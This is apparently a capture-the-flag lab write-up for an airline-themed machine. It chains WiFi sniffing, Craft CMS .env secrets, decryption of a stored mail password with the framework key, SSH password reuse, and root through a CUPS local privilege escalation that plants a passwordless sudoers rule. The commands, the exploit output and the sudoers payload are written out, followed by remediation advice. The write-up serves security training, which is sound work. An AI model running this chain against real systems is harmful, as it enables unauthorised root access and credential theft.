## 1. Recon + foothold

**nmap** shows two services:

```
22/tcp   open  ssh           OpenSSH 9.6p1 Ubuntu (Ubuntu Linux; protocol 2.0)
3389/tcp open  ms-wbt-server Microsoft Terminal Service
Service Info: OSs: Linux, Windows
```

We're handed RDP credentials **contractor** / **Contractor2026!**, so connect in:

```bash
xfreerdp3 +clipboard /u:contractor /v:10.129.152.236 /w:1920 /h:1080
```

That drops us onto the `contractor@airside-ws01` desktop (a Linux box exposing RDP). The workstation has a wireless adapter (`wlan3`) and can see a single network, **"HTB International WiFi"**.

Connecting to it lands on a captive portal at `wifi.international.htb` confirming we're online. The portal page carries a staff notice:

> **HTB Airways staff notice:** the HTB Airways Miles employee portal is reachable on this passenger network at `http://portal.international.htb/miles/`. Please sign in periodically to verify your Miles balance and lounge bookings.

So there is other traffic on this WiFi worth capturing. Put the adapter into monitor mode and sniff:

```bash
sudo ip link set wlan3 down
sudo iw dev wlan3 set type monitor
sudo ip link set wlan3 up
```

Decrypting the captured traffic reveals a staff login being POSTed to `/miles/login.php` on `portal.international.htb`:

```
username,password
jenny,Fl1ghtDeck2026!
```

Logging into the admin panel, we find the version of the Craft CMS which is **5.9.8**.

## 2. Web app recon — Craft CMS

**Concept: fingerprinting**
The dashboard HTML was hand-coded (custom classes, inline SVG, single stylesheet) with no CMS markers in the rendered page — but the .env file later revealed the backend is Craft CMS (built on the Yii2 PHP framework). Lesson: the rendered page can hide the stack; the server-side config reveals it.

**Loot from .env**
```
CRAFT_SECURITY_KEY=IGckihiFK64_lrSgJJ6QLkiPz-ow13Lr
CRAFT_DB_DRIVER=mysql
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_PORT=3306
CRAFT_DB_DATABASE=craft
CRAFT_DB_USER=craftuser
CRAFT_DB_PASSWORD=CraftDB_pw_2026
```

**Why CRAFT_SECURITY_KEY matters.** Craft/Yii uses this single symmetric key for encryptByKey() / decryptByKey() to protect secrets stored in the DB (e.g. the SMTP/mail-relay password). Anyone holding both the key (from .env) and the ciphertext (from the DB) can reverse it — this is the crux of the whole chain.

---

## 3. Database access + the encrypted credential

**Commands**
```bash
mysql -h 127.0.0.1 -u craftuser -p'CraftDB_pw_2026' craft -e "SHOW TABLES;"
# custom table stood out:
mysql -h 127.0.0.1 -u craftuser -p'CraftDB_pw_2026' craft -e "SELECT * FROM htbairways_settings\G"
```

**Loot (htbairways_settings)**

| name | value |
|---|---|
| mailRelayUser | aporter |
| mailRelayHost | mail.htbairways.htb |
| mailRelayPort | 587 |
| mailRelayPassword | (base64 Craft-encrypted ciphertext) |

Ciphertext:
```
u0E7OgbBeWhhPn1HajsFMDg0ZDJhNzUwZTUyNGMxYjBlZDk0MGFkZWE5MmEyMzc0ZjhmMmM4OGNiNTRiNDAzZTA2YWFjM2U5OWU2YWIzMGUPrGNmIwqUOPL3Y0gahxRF5wvwsBHdA3Pf4+d1XnQ4I3W/cqDF7Pr/58qVfPoNl5w=
```

Also noted the DB had a users table with admin + jenny bcrypt `$2y$13$...` hashes — cost-13 bcrypt, impractical to brute force. The intended path was the Craft key-decrypt below, NOT cracking those hashes.

---

## 4. Decrypting with Craft/Yii's native crypto

**Concept**
decryptByKey(data, key) is the inverse of encryptByKey(data, key). The DB value is base64 → decode to raw bytes → pass to the framework's Security component with the CRAFT_SECURITY_KEY. Going through Craft's own console guarantees the exact KDF/MAC parameters that were used to encrypt.

**Command (Craft root = /var/www/portal)**
```bash
cd /var/www/portal
php craft exec 'return Craft::$app->getSecurity()->decryptByKey(
    base64_decode("u0E7OgbBeWhhPn1HajsFMDg0ZDJhNzUwZTUyNGMxYjBlZDk0MGFkZWE5MmEyMzc0ZjhmMmM4OGNiNTRiNDAzZTA2YWFjM2U5OWU2YWIzMGUPrGNmIwqUOPL3Y0gahxRF5wvwsBHdA3Pf4+d1XnQ4I3W/cqDF7Pr/58qVfPoNl5w="),
    "IGckihiFK64_lrSgJJ6QLkiPz-ow13Lr"
);'
```

**Loot:** aporter password: `Skyp0rt_Relay!26` (reused for SSH)

---

## 5. SSH + user flag

```bash
ssh aporter@10.13.37.10        # password: Skyp0rt_Relay!26
cat ~/user.txt
```

---

## 6. Credential summary (quick reference)

| Where | User | Secret |
|---|---|---|
| WiFi PSK | — | Fl1ghtDeck2026! |
| Portal / Miles | jenny | (seen in traffic) |
| MySQL | craftuser | CraftDB_pw_2026 |
| Craft key | — | IGckihiFK64_lrSgJJ6QLkiPz-ow13Lr |
| SSH / mail relay | aporter | Skyp0rt_Relay!26 |

---

## 7. Privesc enumeration — spotting CUPS

As aporter, enumeration pointed at the local printing stack (CUPS):

```bash
# CUPS present on the box
ps aux | grep -i '[c]ups-browsed'
# libcups2t64 ... Common UNIX Printing System(tm) - Core library

# CUPS config dir — root:lp owned, NOT writable by aporter
ls -la /etc/cups/
#   -rw-r----- 1 root lp  cupsd.conf   (mode 640, group lp)
getfacl /etc/cups/cupsd.conf      # "Please ask your administrator." (no access)

# aporter is NOT in lp/lpadmin and has no sudo
id
#   uid=1001(aporter) gid=1001(aporter) groups=1001(aporter)

# version — the critical detail
cups-config --version
#   2.4.16   ← vulnerable (CUPS <= 2.4.16)
```

**Why this matters**
aporter had no sudo, no privileged group, no write access to /etc/cups. Classic privesc vectors (sudo misconfig, SUID, group membership) were all dead ends. The decisive signal was the CUPS version 2.4.16, which is vulnerable to CVE-2026-34990 — a local privilege escalation that does NOT require any of the above. The daemon itself (cupsd, running as root) is tricked into doing the privileged work for us.

---

## 8. Root — CVE-2026-34990 (CUPS <= 2.4.16 local privesc)

**Exploit used**
https://github.com/predyy/CVE-2026-34990/blob/main/poc.py (saved locally as exploit.py, run as aporter)

```bash
nano exploit.py          # paste the PoC
python3 exploit.py
```

**Output observed:**
```
[*] CVE-2026-34990 | user=aporter | cupsd=127.0.0.1:631
[*] coercing cupsd → rogue server ...
[+] captured token: 9D86F20BB7A387FF20AB49494FEB63D5
[*] writing sudoers ...
[+] wrote /etc/sudoers.d/aporter-pwn
[+] ROOT: uid=0(root) gid=0(root) groups=0(root)
[*] run: sudo -i
```

```bash
sudo -i
cat /root/root.txt
```

**How the vulnerability works — concept by concept**

CVE-2026-34990 is a local privilege escalation in OpenPrinting CUPS, versions 2.4.16 and earlier. It chains four distinct primitives:

1. **cupsd runs as root and listens on localhost:631.** Any local user can send IPP/HTTP requests — but admin actions normally require authentication.

2. **Token coercion → leaking the Local auth token.** An unprivileged user coerces cupsd into authenticating to an attacker-controlled IPP service on loopback (the "rogue server"). When cupsd connects, it hands over a reusable Local authorization token. The PoC stands up that rogue listener, triggers cupsd to connect, and captures the token. This is the authentication bypass.

3. **Persisting a file:// printer queue (abusing CUPS-Create-Local-Printer).** With the stolen token, the attacker calls CUPS-Create-Local-Printer with printer-is-shared=true. The bug lets the attacker persist a printer whose backend is a file:// path despite CUPS's FileDevice policy — e.g. a queue that "prints" to /etc/sudoers.d/aporter-pwn.

4. **Arbitrary root file write → privilege escalation.** Because cupsd runs as root, printing a job to that file:// queue causes root to write the job's contents to the target path. The PoC prints a sudoers fragment dropped into /etc/sudoers.d/aporter-pwn:
   ```
   aporter ALL=(ALL) NOPASSWD: ALL
   ```
   This immediately grants aporter passwordless sudo → sudo -i → root shell.

**Why the earlier dead ends didn't matter**
- No sudo rights needed — we create them via the file write.
- No lp/lpadmin membership needed — the token coercion bypasses auth.
- No write access to /etc/cups needed — root (cupsd) does the write for us.

Prerequisites: local shell (aporter via SSH) + reachable cupsd + vulnerable version (2.4.16). All three were satisfied.

**References:**
- predyy PoC — https://github.com/predyy/CVE-2026-34990
- NVD — https://web.nvd.nist.gov/view/vuln/detail?vulnId=CVE-2026-34990
- Red Hat — https://access.redhat.com/security/cve/cve-2026-34990
- Ubuntu — https://ubuntu.com/security/CVE-2026-34990

---

## 9. Remediation (how the box would be fixed)

- Upgrade CUPS past 2.4.16 once a patched build is available for the distro.
- Restrict cupsd exposure: ensure it only listens where needed; block/limit loopback IPP access for untrusted local users.
- Harden /etc/sudoers.d/ handling and monitor for unexpected drop-ins.
- Password hygiene: the chain was amplified by reuse (Fl1ghtDeck2026! WiFi → portal; Skyp0rt_Relay!26 mail → SSH). Unique secrets per service would have broken the chain early. Also, storing an app-reversible mail password guarded only by CRAFT_SECURITY_KEY on the same host means host compromise = credential compromise; use a secrets manager / least-privilege relay account.

---

## 10. Final summary

Full chain, root achieved:
```
WiFi monitor-mode sniff + WPA2 decrypt (Fl1ghtDeck2026!)
  → Craft CMS portal, recovered .env (CRAFT_SECURITY_KEY + DB creds)
  → MySQL: htbairways_settings encrypted mailRelayPassword (aporter)
  → Craft/Yii decryptByKey → Skyp0rt_Relay!26
  → SSH as aporter → USER FLAG
  → CVE-2026-34990 (CUPS 2.4.16) token coercion + file:// queue → root sudoers
  → sudo -i → ROOT FLAG
```